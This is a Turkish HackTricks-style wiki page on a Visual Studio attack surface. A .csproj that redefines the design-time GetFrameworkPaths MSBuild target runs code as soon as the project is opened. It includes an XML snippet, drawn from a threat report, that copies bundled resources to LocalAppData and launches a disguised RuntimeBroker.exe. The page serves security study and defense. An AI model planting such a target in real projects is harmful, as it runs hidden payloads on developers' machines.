# <span class="translation-source-anchor" id="visual-studio-project-design-time-msbuild-execution"></span>Visual Studio Projesi Tasarım Zamanı MSBuild Yürütmesi

{{#include ../banners/hacktricks-training.md}}

Visual Studio'da bir C# projesini açmak, pasif bir okuma işlemi değildir. Tasarım zamanı derlemesi, geliştirici Derle veya Çalıştır'ı seçmeden **önce** IntelliSense'i, başvuruları ve hata ayıklamayı başlatmak için adlandırılmış MSBuild hedeflerini çağırır. `GetFrameworkPaths` bu hedeflerden biridir. Bu hedefi yeniden tanımlayan bir proje, ayrı bir payload tıklaması olmadan proje yükleme işlemini kullanıcı bağlamında kod yürütmeye dönüştürebilir.<sup>[[1]](#references)[[2]](#references)</sup>

Bildirilen proje, kaynak dosyalarını bildirdikten sonra yan yana bulunan bir payload'ı hazırlamak ve başlatmak için değiştirilmiş hedefinin içinde `MakeDir`, `Copy` ve `Exec` kullanıyordu. Bu kısaltılmış alıntı, kaynağın Şekil 6'sında gösterilen yürütme yolunu korur; bağımsız bir XML dosyasına değil, bir `.csproj` dosyasının içine yerleştirilmelidir.<sup>[[1]](#references)</sup>

```xml
<ItemGroup>
  <ResourceFiles Include="Resources\**\*.*" />
</ItemGroup>
<Target Name="GetFrameworkPaths">
  <MakeDir Directories="$(LocalAppData)\Microsoft\RuntimeBrokers" />
  <Copy SourceFiles="@(ResourceFiles)"
        DestinationFolder="$(LocalAppData)\Microsoft\RuntimeBrokers\%(RecursiveDir)"
        SkipUnchangedFiles="true" />
  <Exec Command='start "" "$(LocalAppData)\Microsoft\RuntimeBrokers\RuntimeBroker.exe"' />
</Target>
```

**İçe aktarma sırası önemlidir:** MSBuild bir hedefin *son* tanımını kullanır. Bir proje dosyasına yazılan bir hedefin, daha sonraki bir içe aktarma işlemi onu yeniden tanımlarsa Microsoft hedefinin yerini alacağı garanti değildir. `<Project Sdk="...">` kullanan SDK tarzı projeler, SDK hedeflerini proje gövdesinden sonra örtük olarak içe aktarır; bu nedenle her projede bu geçersiz kılmanın işe yaradığını varsaymak yerine değerlendirilen içe aktarma sırasını inceleyin. `MSBuild.exe -preprocess:expanded.xml project.csproj`, projeyi oluşturmadan içe aktarmaları genişletir ve etkin hedef tanımının yerini bulmaya yardımcı olabilir.<sup>[[3]](#references)[[4]](#references)</sup>

Bu, bir geliştirici projesi yürütme yüzeyidir; VSIX uzantısı yüklemesi değildir ve kendi başına bir ayrıcalık yükseltme yöntemi değildir. Hazırlanan yürütülebilir dosya kötü amaçlı bir yan yana `.exe.config` veya DLL kullanıyorsa, [AppDomainManager ele geçirme ve DLL yan yükleme](../windows-hardening/windows-local-privilege-escalation/dll-hijacking/) konusuyla devam edin.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Unit 42 - Blinder Tunnel Kampanyası Irak Altyapısını Hedef Alıyor](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [2] [Microsoft Learn - Visual Studio Entegrasyonu (MSBuild)](https://learn.microsoft.com/en-us/visualstudio/msbuild/visual-studio-integration-msbuild?view=visualstudio)
- [3] [Microsoft Learn - MSBuild Hedefleri](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-targets)
- [4] [Microsoft Learn - MSBuild Komut Satırı Başvurusu](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-command-line-reference?view=visualstudio)

{{#include ../banners/hacktricks-training.md}}
